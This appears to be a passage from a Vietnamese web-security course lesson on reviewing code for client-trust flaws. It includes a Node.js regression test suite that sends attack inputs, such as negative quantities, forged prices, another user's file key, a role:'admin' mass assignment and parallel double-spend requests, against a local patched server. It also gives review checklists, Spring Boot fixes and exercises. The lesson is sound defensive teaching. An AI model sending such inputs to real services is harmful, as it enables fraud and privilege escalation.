Remaining objects: [{"key":"users/u-binh/private-demo.mp4","owner_id":"u-binh"}]</div>

<p>Mọi đòn tấn công đều bị chặn đứng: số lượng âm trả <code>400</code>, ví của Bình giữ nguyên <code>500.000</code>, An bị trừ đúng giá CSDL <code>200.000</code>, tệp SVG bị hạ an toàn về <code>application/octet-stream</code>, khoá tệp của Bình trả <code>403 KEY_NOT_OWNED</code> và tệp còn nguyên vẹn, đơn hàng chưa thanh toán trả <code>403 PAYMENT_REQUIRED</code>, tuyến <code>PATCH /api/profile</code> bỏ qua <code>role: "admin"</code> nên An vẫn là <code>student</code>, và khi bắn hai đơn <code>200.000</code> song song vào số dư <code>300.000</code> còn lại của An thì đúng một đơn thành công (<code>201</code>) còn đơn thứ hai bị chặn (<code>400</code>), số dư giữ an toàn ở <code>100.000</code>.</p>

<p>Một đợt rà soát bảo mật chỉ thật sự khép lại khi mỗi phát hiện đều trở thành một <strong>bài test hồi quy tự động (regression test)</strong>. Demo 4 khoá cả 6 bản vá (gồm cả mass assignment ở <code>REV-06</code> và chặn tranh chấp số dư song song ở <code>REV-07</code>) thành bộ test <code>node:test</code> vĩnh viễn trên <code>127.0.0.1:18563</code> để không lần sửa mã tương lai nào lỡ tay đưa lỗi tin client quay trở lại:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</span>
<span class="tok-comment">// Chạy bằng: node --test --test-reporter=spec chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</span>
<span class="tok-comment">// Biến từng phát hiện rà soát bằng mắt thành bài test hồi quy tự động vĩnh viễn.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18563;
const BASE = &#96;http://127.0.0.1:&#36;{PORT}&#96;;
const TOKENS = { 'tok-an': { userId: 'u-an' }, 'tok-binh': { userId: 'u-binh' } };
const ACTIVE_TYPES = new Set(['text/html', 'image/svg+xml', 'application/javascript', 'text/javascript', 'application/xml', 'text/xml']);
const ACTIVE_EXT_RE = /&#92;.(html?|svg|js|mjs|xhtml|xml)$/i;

function safePresignContentType(declaredType, filename) {
  const norm = String(declaredType || '').split(';')[0].trim().toLowerCase();
  return (!norm || ACTIVE_TYPES.has(norm) || ACTIVE_EXT_RE.test(String(filename || '')))
    ? 'application/octet-stream'
    : norm;
}

function keyBelongsToUser(key, userId) {
  const s = String(key || '');
  return !s.includes('..') &amp;&amp; !s.includes('&#92;&#92;') &amp;&amp; s.startsWith(&#96;users/&#36;{userId}/&#96;);
}

let db;
let server;

test.before(async () =&gt; {
  db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE users (id TEXT PRIMARY KEY, display_name TEXT NOT NULL, role TEXT NOT NULL);
    CREATE TABLE wallets (user_id TEXT PRIMARY KEY, balance INTEGER NOT NULL);
    CREATE TABLE products (id TEXT PRIMARY KEY, unit_price INTEGER NOT NULL);
    CREATE TABLE orders (id INTEGER PRIMARY KEY AUTOINCREMENT, owner_id TEXT NOT NULL, total INTEGER NOT NULL, status TEXT NOT NULL);
    CREATE TABLE objects (key TEXT PRIMARY KEY, owner_id TEXT NOT NULL);
    INSERT INTO users VALUES ('u-an', 'An Nguyen', 'student'), ('u-binh', 'Binh Tran', 'student');
    INSERT INTO wallets VALUES ('u-an', 500000), ('u-binh', 500000);
    INSERT INTO products VALUES ('book-sec', 200000);
    INSERT INTO orders (owner_id, total, status) VALUES ('u-an', 200000, 'PENDING');
    INSERT INTO objects VALUES ('users/u-binh/private-demo.mp4', 'u-binh');
  &#96;);

  server = http.createServer(async (req, res) =&gt; {
    const auth = req.headers.authorization || '';
    const session = TOKENS[auth.startsWith('Bearer ') ? auth.slice(7) : ''];
    if (!session) { res.writeHead(401).end(); return; }

    let raw = '';
    for await (const chunk of req) raw += chunk;
    const body = raw ? JSON.parse(raw) : {};
    const url = new URL(req.url, BASE);

    const json = (code, payload) =&gt; {
      res.writeHead(code, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(payload));
    };

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders') {
      const { productId, quantity } = body;
      if (typeof productId !== 'string' || !Number.isInteger(quantity) || quantity &lt; 1 || quantity &gt; 20) {
        return json(400, { error: 'INVALID_ORDER_INPUT' });
      }
      const product = db.prepare('SELECT unit_price FROM products WHERE id = ?').get(productId);
      if (!product) return json(404, { error: 'PRODUCT_NOT_FOUND' });
      await new Promise((r) =&gt; setTimeout(r, 20));
      const total = product.unit_price * quantity;
      const debit = db.prepare('UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?')
        .run(total, session.userId, total);
      if (debit.changes !== 1) return json(400, { error: 'INSUFFICIENT_BALANCE' });
      const info = db.prepare('INSERT INTO orders (owner_id, total, status) VALUES (?, ?, ?)').run(session.userId, total, 'PAID');
      return json(201, { orderId: Number(info.lastInsertRowid), payerId: session.userId, total });
    }

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
      return json(200, { signedContentType: safePresignContentType(body.contentType, body.filename) });
    }

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
      if (!keyBelongsToUser(body.key, session.userId)) return json(403, { error: 'KEY_NOT_OWNED' });
      return json(200, { ok: true });
    }

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders/1/download') {
      const order = db.prepare('SELECT status FROM orders WHERE id = 1 AND owner_id = ?').get(session.userId);
      if (!order || order.status !== 'PAID') return json(403, { error: 'PAYMENT_REQUIRED' });
      return json(200, { ok: true });
    }

    if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
      const { displayName } = body;
      if (typeof displayName !== 'string' || displayName.trim().length &lt; 1 || displayName.length &gt; 60) {
        return json(400, { error: 'INVALID_DISPLAY_NAME' });
      }
      db.prepare('UPDATE users SET display_name = ? WHERE id = ?').run(displayName.trim(), session.userId);
      const updated = db.prepare('SELECT id, display_name, role FROM users WHERE id = ?').get(session.userId);
      return json(200, { id: updated.id, displayName: updated.display_name, role: updated.role });
    }

    json(404, { error: 'NOT_FOUND' });
  });

  await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));
});

test.after(() =&gt; {
  server.close();
  db.close();
});

async function send(p, body, token = 'tok-an', method = 'POST') {
  const res = await fetch(&#96;&#36;{BASE}&#36;{p}&#96;, {
    method,
    headers: { 'Content-Type': 'application/json', Authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify(body),
  });
  return { status: res.status, data: await res.json() };
}

test('REV-01: Rejects negative or non-integer quantity on order creation', async () =&gt; {
  const res = await send('/api/orders', { productId: 'book-sec', quantity: -2, unitPrice: 1 });
  assert.equal(res.status, 400);
  assert.equal(res.data.error, 'INVALID_ORDER_INPUT');
});

test('REV-02: Ignores client userId and unitPrice; bills session owner using DB price', async () =&gt; {
  const res = await send('/api/orders', { userId: 'u-binh', productId: 'book-sec', unitPrice: 1, quantity: 1 });
  assert.equal(res.status, 201);
  assert.equal(res.data.payerId, 'u-an');
  assert.equal(res.data.total, 200000);
  const binh = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-binh');
  assert.equal(binh.balance, 500000);
});

test('REV-03: Downgrades active HTML/SVG upload ContentType to application/octet-stream', async () =&gt; {
  const res = await send('/api/uploads/presign', { filename: 'x.svg', contentType: 'image/svg+xml' });
  assert.equal(res.status, 200);
  assert.equal(res.data.signedContentType, 'application/octet-stream');
});

test('REV-04: Blocks upload completion for another user object key with 403 KEY_NOT_OWNED', async () =&gt; {
  const res = await send('/api/uploads/complete', { key: 'users/u-binh/private-demo.mp4' });
  assert.equal(res.status, 403);
  assert.equal(res.data.error, 'KEY_NOT_OWNED');
});

test('REV-05: Denies download of PENDING order even when client sends clientStatus=PAID', async () =&gt; {
  const res = await send('/api/orders/1/download', { clientStatus: 'PAID' });
  assert.equal(res.status, 403);
  assert.equal(res.data.error, 'PAYMENT_REQUIRED');
});

test('REV-06: Ignores extra role field on PATCH /api/profile (blocks mass assignment)', async () =&gt; {
  const res = await send('/api/profile', { displayName: 'An Updated', role: 'admin' }, 'tok-an', 'PATCH');
  assert.equal(res.status, 200);
  assert.equal(res.data.role, 'student');
  const row = db.prepare('SELECT role FROM users WHERE id = ?').get('u-an');
  assert.equal(row.role, 'student');
});

test('REV-07: Prevents parallel TOCTOU double-spend on wallet balance', async () =&gt; {
  const [a, b] = await Promise.all([
    send('/api/orders', { productId: 'book-sec', quantity: 2 }, 'tok-binh'),
    send('/api/orders', { productId: 'book-sec', quantity: 2 }, 'tok-binh'),
  ]);
  const statuses = [a.status, b.status].sort((x, y) =&gt; x - y);
  assert.deepEqual(statuses, [201, 400]);
  const rejected = a.status === 400 ? a : b;
  assert.equal(rejected.data.error, 'INSUFFICIENT_BALANCE');
  const binh = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-binh');
  assert.equal(binh.balance, 100000);
});</code></pre>

<p>Chạy <code>node --test --test-reporter=spec chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</code>:</p>
<div class="out">✔ REV-01: Rejects negative or non-integer quantity on order creation (22.217917ms)
✔ REV-02: Ignores client userId and unitPrice; bills session owner using DB price (25.007625ms)
✔ REV-03: Downgrades active HTML/SVG upload ContentType to application/octet-stream (2.163125ms)
✔ REV-04: Blocks upload completion for another user object key with 403 KEY_NOT_OWNED (3.975208ms)
✔ REV-05: Denies download of PENDING order even when client sends clientStatus=PAID (2.481292ms)
✔ REV-06: Ignores extra role field on PATCH /api/profile (blocks mass assignment) (3.014083ms)
✔ REV-07: Prevents parallel TOCTOU double-spend on wallet balance (25.132458ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 202.341708</div>

<p>Mỗi khi bạn mở một route lạ hay một Pull Request mới, hãy lướt mắt theo đúng 6 điểm dừng dưới đây theo thứ tự:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Ai đang gọi? (Xác thực — AuthN)</div><div class="lz-nsub">Route có buộc đăng nhập, kiểm hiệu lực phiên/<code>roleVersion</code>, và tuyệt đối không lấy <code>userId</code> từ body, query hay header tự đặt không?</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Họ có quyền trên ĐÚNG bản ghi này không? (Phân quyền / IDOR)</div><div class="lz-nsub">Mọi thao tác đọc, sửa, xoá hay hoàn tất upload có đối chiếu <code>owner_id === session.userId</code> (hoặc vai trò rõ ràng) ở cả handler LẪN câu truy vấn không?</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chính xác trường nào được đi vào? (Dữ liệu vào &amp; Gán hàng loạt)</div><div class="lz-nsub">Các trường có nằm trong danh sách trắng kèm kiểm kiểu, số nguyên và miền giá trị không (không <code>...req.body</code>, không số lượng âm, không object lạ)?</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Chân lý nằm ở đâu? (Logic nghiệp vụ)</div><div class="lz-nsub">Giá bán, giảm giá, hạn mức và trạng thái bước thanh toán có đọc từ CSDL thay vì tin vào gói JSON hay bộ nhớ trình duyệt không?</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Lỗi hoặc chạy song song thì sao? (Trạng thái &amp; Tranh chấp)</div><div class="lz-nsub">Nhánh lỗi có rò stack trace, bỏ lại tệp mồ côi, quên rollback hay cho phép hai request song song rút âm cùng một ví không?</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Có nhánh anh em nào khác không? (Lệch giữa nhiều đường)</div><div class="lz-nsub">Grep mọi route, Server Action, socket handler và cron job khác cùng đụng vào bảng hoặc bucket đó — chắc chắn mọi nhánh anh em đều qua chung một chốt kiểm.</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chỉ vá đúng một route mình đang mở mà bỏ sót các nhánh anh em.</strong> Trong dự án thật, hiếm khi chỉ có một con đường duy nhất để tải tệp, cập nhật tài khoản hay đăng nhập. Bạn có thể tăng cứng <code>POST /api/upload</code> qua <code>multer</code> trong khi tuyến <code>POST /api/uploads/presign</code> mới hơn hay tuyến đính kèm trên app di động lại đi vòng qua chốt kiểm đó; hoặc bạn kiểm <code>roleVersion</code> trong Socket.IO nhưng các tuyến REST và <code>/auth/refresh</code> lại quên kiểm. Hễ bắt được một lỗi khi rà soát, hãy lập tức grep toàn bộ các đích anh em trên cả repo để vá cả <em>lớp lỗi</em> thay vì vá lẻ một dòng.</p></div>

<h3>7. Cách làm đúng vs. cách làm chưa đủ mà nhiều người tưởng đủ</h3>
<table>
<thead>
<tr><th>Cách làm chưa đủ (trông có vẻ an toàn nhưng vẫn hở)</th><th>Vì sao trượt khi rà soát</th><th>Cách làm đúng</th></tr>
</thead>
<tbody>
<tr><td>Đặt <code>min="1"</code> trên thẻ input HTML hoặc chỉ kiểm Zod ở form React</td><td>Kẻ xấu bỏ qua hoàn toàn trình duyệt, dùng <code>curl</code> hoặc DevTools gửi thẳng <code>quantity: -3</code></td><td>Kiểm <code>Number.isInteger(quantity) &amp;&amp; quantity &gt;= 1 &amp;&amp; quantity &lt;= max</code> ở server VÀ đặt ràng buộc CSDL</td></tr>
<tr><td>Dùng danh sách đen kiểu <code>delete req.body.role</code> trước khi trải <code>...req.body</code></td><td>Bỏ lọt mọi cột nhạy cảm khác (<code>emailVerified</code>, <code>balance</code>, <code>plan</code>, <code>roleVersion</code>) được thêm về sau</td><td>Dùng danh sách trắng rõ ràng (chỉ tách hoặc chọn đúng những trường người dùng được phép sửa)</td></tr>
<tr><td>Kiểm <code>key</code> lưu trữ client gửi bằng regex kiểu <code>^users/.+&#92;.mp4$</code></td><td>Khớp luôn cả key của người khác (<code>users/u-binh/private.mp4</code>) hoặc chuỗi lùi thư mục (<code>..</code>)</td><td><strong>Tốt nhất:</strong> server tự sinh khoá lưu trữ (ví dụ UUID) ở bước presign, lưu vào CSDL, rồi bước <code>complete</code> chỉ nhận ID bản ghi để tra CSDL — client không bao giờ gửi key lên. Nếu API cũ bắt buộc nhận key, phải kiểm tiền tố cứng <code>users/&#36;{session.userId}/</code> không chứa <code>..</code>/<code>&#92;</code> VÀ kiểm lại chủ sở hữu trong truy vấn dọn dẹp/cron</td></tr>
<tr><td>Kiểm <code>if (wallet.balance &gt;= total)</code> trong JS rồi mới chạy <code>UPDATE wallets SET balance = balance - ?</code></td><td>Hai request gửi cùng lúc đều lọt qua lệnh <code>if</code> và trừ âm số dư ví (điều kiện tranh chấp / TOCTOU)</td><td>Ràng buộc nguyên tử ngay trong SQL (<code>UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?</code> và kiểm <code>changes === 1</code>)</td></tr>
<tr><td>Tin vào dòng comment kiểu <code>// Đã kiểm ở middleware</code> hoặc <code>// Đã chặn mọi đường upload</code></td><td>Refactor và route thêm sau âm thầm làm comment sai lệch; comment không chạy lúc runtime</td><td>Tự xác minh bằng cách truy vết các chỗ gọi thật qua <code>git grep</code> và viết test tự động</td></tr>
<tr><td>Chỉ test luồng đẹp (người dùng đăng nhập hợp lệ bấm nút bình thường)</td><td>Bỏ sót IDOR, số âm, nhảy cóc bước thanh toán và lỗi gộp tài khoản OAuth chưa xác thực</td><td>Thử dữ liệu thù địch: ID/key của người khác, số âm/0/cực lớn, token cũ đã thu hồi, nhảy bước</td></tr>
</tbody>
</table>

<h3>8. Bên Spring Boot / Java thì sao? — và các bẫy rà soát nâng cao</h3>
<p>Bên <strong>Spring Boot 3 + Spring Security 6</strong> (<a href="/courses/spring-boot">khoá Spring Boot</a>), quy tắc chống tin client áp dụng y hệt — và có một lỗi đặc trưng của Java xuất hiện liên tục trong đồ án sinh viên lẫn PR của dev mới: nhận thẳng lớp JPA <code>@Entity</code> làm tham số <code>@RequestBody</code> ở controller (ví dụ <code>createOrder(@RequestBody Order order)</code>), vô tình mở toang toàn bộ cột nhạy cảm của thực thể (<code>unitPrice</code>, <code>status</code>, <code>ownerId</code>) cho lỗi gán hàng loạt! Cách làm chuẩn là tạo một <strong>Java <code>record</code> DTO</strong> (Data Transfer Object — đối tượng gọn chỉ chứa đúng các trường API cho phép nhận, thay vì lộ toàn bộ thực thể CSDL) đi kèm annotation kiểm hợp lệ (<code>@NotBlank</code>, <code>@Min</code>, <code>@Max</code>), lấy <code>userId</code> của người gọi duy nhất từ trường <code>sub</code> (subject) trong JWT đã xác thực qua <code>@AuthenticationPrincipal</code> (annotation của Spring Security tiêm đối tượng người dùng đã xác thực từ ngữ cảnh bảo mật), và truy vấn ở repository luôn kèm cả mã bản ghi lẫn mã chủ sở hữu.</p>
<p><em>(Đoạn mã Spring Boot dưới đây tách thành hai tệp Java vì Java chỉ cho phép một kiểu <code>public</code> ở cấp cao nhất trên mỗi tệp — dùng để minh hoạ, không chạy trong môi trường Node.js của bài; bảo đảm đúng cùng các bất biến bảo mật như Demo 3 ở trên.)</em></p>
<pre><code class="language-java"><span class="tok-comment">// src/main/java/com/labshop/order/CreateOrderRequest.java</span>
package com.labshop.order;

import jakarta.validation.constraints.Max;
import jakarta.validation.constraints.Min;
import jakarta.validation.constraints.NotBlank;

<span class="tok-comment">// DTO danh sách trắng: client không thể chèn thêm unitPrice, status hay ownerId</span>
public record CreateOrderRequest(
    @NotBlank String productId,
    @Min(1) @Max(20) int quantity
) {}</code></pre>
<pre><code class="language-java"><span class="tok-comment">// src/main/java/com/labshop/order/OrderController.java</span>
package com.labshop.order;

import jakarta.validation.Valid;
import org.springframework.security.core.annotation.AuthenticationPrincipal;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.web.bind.annotation.*;

@RestController
@RequestMapping("/api/orders")
public class OrderController {
  private final OrderService orderService;

  public OrderController(OrderService orderService) {
    this.orderService = orderService;
  }

  @PostMapping
  public OrderResponse createOrder(
      @AuthenticationPrincipal Jwt jwt,
      @Valid @RequestBody CreateOrderRequest req) {
    <span class="tok-comment">// Người thực hiện lấy duy nhất từ subject (userId) của JWT đã xác thực, không lấy từ body</span>
    String actorId = jwt.getSubject();
    <span class="tok-comment">// Service tra giá sản phẩm từ CSDL và trừ số dư nguyên tử</span>
    return orderService.placeOrder(actorId, req.productId(), req.quantity());
  }

  @PostMapping("/{orderId}/download")
  public DownloadResponse download(
      @AuthenticationPrincipal Jwt jwt,
      @PathVariable Long orderId) {
    <span class="tok-comment">// Repository lọc theo CẢ orderId LẪN ownerId rồi mới kiểm trạng thái PAID trong CSDL</span>
    return orderService.authorizeDownload(orderId, jwt.getSubject());
  }
}</code></pre>

<p><strong>Ba bẫy rà soát nâng cao mà kỹ sư nhiều kinh nghiệm và phỏng vấn viên rất hay soi:</strong></p>
<ol>
<li><strong>Lỗi tin dữ liệu bậc hai (Second-order / stored trust):</strong> Dữ liệu từ client được lưu vào CSDL an toàn vào thứ Hai (ví dụ tên hồ sơ, URL webhook hay khoá tệp upload), rồi sang thứ Ba một cron job, trình xuất CSV/PDF hay trang quản trị đọc cột đó từ CSDL ra và tin rằng nó là "dữ liệu nội bộ sạch". Hãy nhớ: <em>dữ liệu không tự trở nên sạch chỉ vì đã ngủ qua đêm trong PostgreSQL</em> — luôn truy vết dữ liệu client đã lưu sang cả tác vụ chạy nền và màn hình admin.</li>
<li><strong>Điều kiện tranh chấp / TOCTOU (Time-of-Check to Time-of-Use — khe hở giữa lúc kiểm và lúc dùng):</strong> Mã kiểm tra <em>"mã giảm giá này đã dùng chưa?"</em> hoặc <em>"số dư &ge; 200.000 không?"</em> bằng một câu truy vấn rồi cập nhật ở câu truy vấn thứ hai có thể bị vượt qua bằng cách bắn nhiều request song song cách nhau vài mili-giây. Khi rà soát, hãy đánh dấu mọi đoạn xử lý tiền, hạn mức, mã giảm giá hoặc giữ chỗ kiểm tra bằng JS/Java thay vì dùng điều kiện SQL nguyên tử, ràng buộc duy nhất (unique constraint) hoặc khoá dòng (<code>SELECT ... FOR UPDATE</code>).</li>
<li><strong>Lỗi chuyển trạng thái tài khoản (vượt ngoài một tuyến đơn lẻ):</strong> Nhiều lỗ hổng chỉ lộ ra khi hai tính năng ghép lại — như đăng ký email/mật khẩu + đăng nhập OAuth gộp vào tài khoản chưa xác thực mà không xoá mật khẩu cài sẵn, hay đặt lại mật khẩu nhưng quên thu hồi refresh token. Khi rà soát mảng xác thực, hãy vẽ nhanh sơ đồ trạng thái (<code>CHƯA_XÁC_THỰC</code> &rarr; <code>ĐÃ_XÁC_THỰC</code> &rarr; <code>ĐÃ_ĐỔI_MẬT_KHẨU</code> &rarr; <code>BỊ_KHOÁ</code>) và soát từng mũi tên chuyển đổi.</li>
</ol>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — quên mất rằng "dữ liệu đọc từ CSDL" vẫn có thể do kẻ xấu điều khiển.</strong> Nhiều người rà soát thả lỏng cảnh giác ngay khi thấy biến được đọc từ PostgreSQL hay Redis (<code>const job = await db.cleanupJobs.findMany()</code>). Nếu người dùng từng tác động được lên cột <code>job.objectKey</code> lúc tạo hàng, rồi cron job gọi thẳng <code>r2.deleteObject(job.objectKey)</code> mà không đối chiếu <code>job.objectKey.startsWith(&#96;users/&#36;{job.ownerId}/&#96;)</code>, bạn dính ngay lỗ hổng xoá tệp bậc hai. Luôn phân biệt rõ nguồn gốc từng cột CSDL: do server tự sinh hay do người dùng cung cấp.</p></div>

<h3>Ở công ty làm thế nào</h3>
<p>Ở các đội kỹ thuật chuyên nghiệp — cả công ty gia công phần mềm lớn lẫn công ty sản phẩm nơi bạn sắp thực tập OJT — rà soát bảo mật mã nguồn được tổ chức gọn gàng để nhanh và tôn trọng nhau chứ không biến thành nút cổ chai:</p>
<ul>
<li><strong>Hai chế độ rà soát:</strong> (1) <em>Rà soát theo thay đổi (diff-focused review)</em> trên từng Pull Request hằng ngày — người duyệt bám bản đồ 6 điểm dừng để soi các route mới, sửa đổi middleware xác thực, câu ghi CSDL mới và dữ liệu từ client (<a href="/courses/agile-teamwork">khoá Software Teamwork &amp; Code Review</a>); (2) <em>Rà soát sâu theo mối đe doạ (threat-driven deep review)</em> trước khi mở tính năng rủi ro cao (thanh toán, OAuth/SSO, tải tệp, đổi vai trò), trong đó kỹ sư lâu năm hoặc AppSec truy vết trọn luồng dữ liệu từ đầu đến cuối.</li>
<li><strong>CODEOWNERS cho thư mục nhạy cảm:</strong> Kho mã đặt tệp <code>.github/CODEOWNERS</code> để bất kỳ PR nào sửa <code>src/middleware/auth*</code>, <code>src/services/payment*</code>, <code>src/routes/upload*</code> hay <code>next.config.*</code> đều tự động yêu cầu duyệt từ những người nắm chắc bảo mật.</li>
<li><strong>Viết góp ý review xây dựng, có hành động cụ thể:</strong> Người review tốt không viết chung chung "chỗ này không an toàn", mà nêu đủ 3 ý ngắn gọn: <em>Rủi ro</em> (kẻ xấu làm được gì), <em>Đường đi dữ liệu</em> (từ dòng A &rarr; dòng B), và <em>Gợi ý vá</em> (ví dụ "Tra <code>unit_price</code> từ bảng <code>products</code> thay vì <code>req.body.unitPrice</code> và thêm một test hồi quy cho số lượng âm").</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"Bạn mới vào dự án và được giao 30 phút rà soát bảo mật cho một repo Node/Express 50 tệp. Bạn sẽ bắt đầu từ đâu?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Không đọc theo thứ tự bảng chữ cái. Bước 1: lập bản đồ toàn bộ điểm vào (routes, Server Actions, sockets, cron jobs) để tìm ngay tuyến quên middleware xác thực/quản trị. Bước 2: grep các đích nhạy cảm (SQL thô, thanh toán/ví, tải/xoá tệp, gọi <code>fetch</code> ra ngoài, đổi vai trò) rồi truy vết ngược xem mọi chỗ gọi có kiểm dữ liệu và chủ sở hữu không. Bước 3: đọc kỹ các luồng nghiệp vụ trọng yếu để săn lỗi tin client (giá tiền, <code>userId</code>, gán hàng loạt, nhảy bước).</li>
<li><strong>"Các công cụ quét tự động (Semgrep, CodeQL, ZAP) đều báo xanh hết trên một Pull Request. Vì sao đội vẫn cần rà soát mã nguồn bằng mắt?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Máy quét rất giỏi bắt mẫu cú pháp quen và thiếu header, nhưng không hiểu luật nghiệp vụ của sản phẩm. Máy quét không biết <code>unitPrice</code> phải đọc từ CSDL thay vì <code>req.body</code>, không biết khoá tệp ở bước hoàn tất upload phải thuộc về <code>req.user.id</code>, không nhận ra lỗi tranh chấp dùng mã giảm giá hai lần, hay chuyện gộp OAuth vào tài khoản chưa xác thực phải xoá mật khẩu cũ.</li>
<li><strong>"Khi review PR bạn thấy dòng <code>router.patch('/api/profile', requireAuth, (req, res) =&gt; db.users.update({ where: { id: req.user.id }, data: req.body }))</code>. Đoạn này sai ở đâu và sửa thế nào?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Đây là lỗi gán hàng loạt (mass assignment — tin dữ liệu client): dù đã đăng nhập, truyền thẳng <code>req.body</code> cho phép người dùng tự chèn <code>role: "admin"</code>, <code>emailVerified: true</code> hoặc cột số dư. Cách vá là kiểm hợp lệ và chỉ chọn đúng danh sách trắng các trường được sửa (ví dụ <code>displayName</code>, <code>bio</code>), không bao giờ trải thẳng <code>req.body</code> vào lệnh ghi ORM, đồng thời thêm test tự động gửi kèm <code>role: "admin"</code> để khẳng định vai trò không bị đổi. (Bạn sẽ luyện thêm nhiều câu hỏi phỏng vấn bảo mật ở <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">Bài 10.4</a>.)</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy lần lượt cả 4 script demo trên máy bạn: <code>node chay/sec-10-3-ra-soat/01-dataflow-map.mjs</code>, <code>node chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</code>, <code>node chay/sec-10-3-ra-soat/03-audit-client-trust-fixed.mjs</code> và <code>node --test --test-reporter=spec chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</code>. Đối chiếu số dư ví cuối cùng và danh sách tệp còn lại giữa Demo 2 và Demo 3.</li>
<li>Tạo một bản sao cục bộ của tệp <code>chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</code> và thêm lỗi tin client thứ 7: tuyến <code>POST /api/orders</code> đọc thẳng trường <code>discountPercent</code> từ <code>req.body</code>, cho phép kẻ xấu gửi <code>discountPercent: 100</code> (hoặc <code>150</code>!). Chạy tái hiện đòn tấn công cục bộ trên <code>127.0.0.1</code>.</li>
<li>Trong một bản sao cục bộ của tệp <code>chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</code>, thêm ca test hồi quy thứ 8 <code>REV-08</code>: gửi <code>{ productId: 'book-sec', quantity: 1, discountPercent: 100 }</code> và khẳng định server bỏ qua <code>discountPercent</code>, vẫn trừ đủ <code>200000</code> (hoặc chỉ chấp nhận mã giảm giá hợp lệ tra ở server).</li>
<li>Mở một tệp route thật trong chính dự án Node/Express hoặc Next.js của bạn (như đồ án SWP391 hoặc web cá nhân) và đi theo bản đồ 6 điểm dừng ở Mục 6: liệt kê mọi trường đọc từ <code>req.body</code>/<code>req.query</code>/<code>req.params</code> và xác nhận nguồn chân lý của từng trường đang nằm ở đâu.</li>
</ol>
<p><strong>Đạt khi:</strong> Bộ test hồi quy bạn mở rộng chạy xanh <code>8/8</code> ca (gồm cả <code>REV-08</code>), và bạn có ghi chú truy vết luồng dữ liệu cho ít nhất một tệp route thật trong dự án của mình (sẵn sàng bước vào săn 10 lỗ hổng cuối khoá ở <a href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">Bài 11.1</a>).</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Source (nguồn dữ liệu đầu vào)</span><span class="v">Mọi cửa ngõ nơi dữ liệu bên ngoài chưa tin cậy đi vào ứng dụng (<code>req.body</code>, <code>req.query</code>, <code>req.params</code>, header, cookie, tệp tải lên).</span></div>
<div class="kv"><span class="k">Sink (đích nhạy cảm)</span><span class="v">Hành động có tác động lớn (truy vấn SQL, trừ ví tiền, xoá tệp, tạo URL ký sẵn, chèn HTML, gọi HTTP ra ngoài) nơi dữ liệu bẩn có thể gây thiệt hại.</span></div>
<div class="kv"><span class="k">Trust boundary (ranh giới tin cậy)</span><span class="v">Đường phân cách giữa phía không đáng tin (trình duyệt, app di động, API ngoài) và phần xử lý đáng tin bên trong server của bạn.</span></div>
<div class="kv"><span class="k">Client trust (lỗi tin client)</span><span class="v">Nhóm lỗ hổng khi server tin vào giá trị do client kiểm soát (giá tiền, dấu số lượng, <code>userId</code>, kiểu MIME, khoá tệp, trạng thái thanh toán) thay vì tự chốt ở server.</span></div>
<div class="kv"><span class="k">Forward &amp; backward tracing (truy vết xuôi &amp; ngược)</span><span class="v">Hai hướng rà soát bổ trợ nhau: đi xuôi từ dữ liệu đầu vào tới đích, và đi ngược từ đích nguy hiểm lên mọi nơi gọi nó.</span></div>
<div class="kv"><span class="k">Second-order bug (lỗi bậc hai)</span><span class="v">Lỗ hổng xảy ra khi dữ liệu client được lưu vào CSDL trước rồi về sau bị cron job, trình xuất dữ liệu hoặc trang quản trị đọc ra và tin tưởng mù quáng.</span></div>
<div class="kv"><span class="k">TOCTOU / Race condition (điều kiện tranh chấp)</span><span class="v">Time-of-Check to Time-of-Use: khe hở thời gian giữa lúc kiểm tra điều kiện (như số dư ví) và lúc cập nhật, dễ bị phá bằng nhiều request gửi song song.</span></div>
